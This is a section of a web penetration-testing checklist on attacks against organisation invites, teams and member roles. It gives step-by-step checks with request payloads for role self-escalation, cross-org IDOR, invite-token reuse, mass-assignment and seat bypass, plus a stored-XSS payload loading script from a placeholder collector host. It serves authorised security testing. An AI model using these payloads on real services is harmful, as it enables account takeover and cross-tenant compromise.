<!-- status: done -->
## WEB-FXN-18 · Invite / team / member management {#web-fxn-18}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-IAM-03](#web-iam-03) · **🔧 Payload bank** [→21](#web-hunt-21) · [→41](#web-hunt-41) · **Checks** 11 (5×P1, 4×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Feature · orgs, teams, invites, roles — comprehensive, step-by-step. Benign proof only, on your own orgs. Tooling: Burp (Proxy/Repeater/Turbo Intruder/Sequencer), two accounts + two orgs.

### Checks (priority order)

#### 🔴 **P1** Self-grant elevated role on invite/join
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the invite-accept / join request sets your role.

1. Capture the accept/join request; in Repeater change role from member to admin/owner.
2. Re-read your membership to confirm the role stuck.
3. Also check whether the first user of a brand-new org auto-owns, then repeat against an existing org.

~~~~text
PAYLOAD: POST /org/{id}/join {"role":"owner"} · accept-invite {"role":"admin"}
~~~~

**Confirm:** you join with a role you weren't granted.  
**Escalate:** org-owner takeover.

#### 🔴 **P1** Invite IDOR / cross-org add
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** invite/member endpoints carry org/user ids.

1. From your org, capture the add-member request; swap org_id to another org you don't control.
2. Add yourself (or invite/remove members) there; confirm the membership change.

~~~~text
PAYLOAD: POST /org/{OTHER}/members {"user":<ME>,"role":"admin"}
~~~~

**Confirm:** you add/modify members of a foreign org.  
**Escalate:** cross-tenant compromise.

#### 🔴 **P1** Invite-token reuse / forge / predictable
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** invites use a token/link.

1. Reuse a consumed invite; use one after revocation; redeem a token issued to someone else.
2. Run Sequencer on a batch of invite tokens to gauge entropy/predictability.

~~~~text
PAYLOAD: replay an invite token · redeem {OTHER-token} · Sequencer on ~50 tokens
~~~~

**Confirm:** a reused/foreign/predictable invite is accepted.  
**Escalate:** unauthorized org access.

#### 🟠 **P2** Remove / downgrade owner or last-admin
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** member-management actions can target privileged members.

1. As a low-priv member, try to remove/downgrade the org owner or the last admin (lockout).
2. Try demoting other members you shouldn't control.

~~~~text
PAYLOAD: POST /org/{id}/members/{owner}/role {"role":"member"}
~~~~

**Confirm:** you alter a privileged member you shouldn't.  
**Escalate:** takeover / lockout DoS.

#### 🟠 **P2** Email-domain auto-join trust
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** joining trusts the email domain.

1. Sign up / request join with an @target.com or partner-domain address.
2. Check whether you auto-join a staff/privileged org.

~~~~text
PAYLOAD: join with attacker@target.com
~~~~

**Confirm:** the domain grants org/staff access.  
**Escalate:** privesc.

#### 🟠 **P2** Mass-assignment on the member object
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** member create/update binds the request body.

1. Inject permissions/scopes/role/seat fields beyond the UI on a member create/update.
2. Re-read the membership to confirm persistence.

~~~~text
PAYLOAD: {"user":<B>,"permissions":["*"],"role":"admin"}
~~~~

**Confirm:** injected permissions persist.

#### 🟠 **P2** Seat / quota / billing bypass
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** paid seats are limited.

1. Add members past the paid seat limit via a parallel race or a direct API call.
2. Confirm over-seat membership without an upgrade.

~~~~text
PAYLOAD: parallel add-member ×N over the seat cap
~~~~

**Confirm:** you exceed paid seats.  
**Escalate:** financial.

#### 🟡 **P3** Stored XSS in org/team/member names
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** names render in dashboards/invite emails.

1. Plant a blind-XSS marker in the org/team/display name.
2. Use a self-hosted collector; wait for an admin/member view.

~~~~text
PAYLOAD: team name = '"><script src=//YOUR-COLLECTOR/x.js></script>
~~~~

**Confirm:** the collector fires in a member/admin view.  
**Escalate:** admin XSS.

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop.

#### 🔴 **P1** Hidden-admin via duplicate invite with different roles · H1 #1596663 (Reddit, 186 votes)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the same email can be invited to one org multiple times with different roles.

1. Invite the same account to the org several times, each with a different role.
2. Accept — you end up with an admin membership the owner can't see or remove.

**Confirm:** an undetectable/unremovable admin membership exists.  
**Impact:** stealth persistence with admin actions.

#### 🔴 **P1** Role mass-assignment at invite / accept
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the invite or accept request carries the role.

1. Intercept the invite/accept; set role to admin/owner.

~~~~text
PAYLOAD: {"email":"you@x.com","role":"owner"}
~~~~

**Confirm:** you join at a higher role than granted.  
**Impact:** privesc / org takeover.
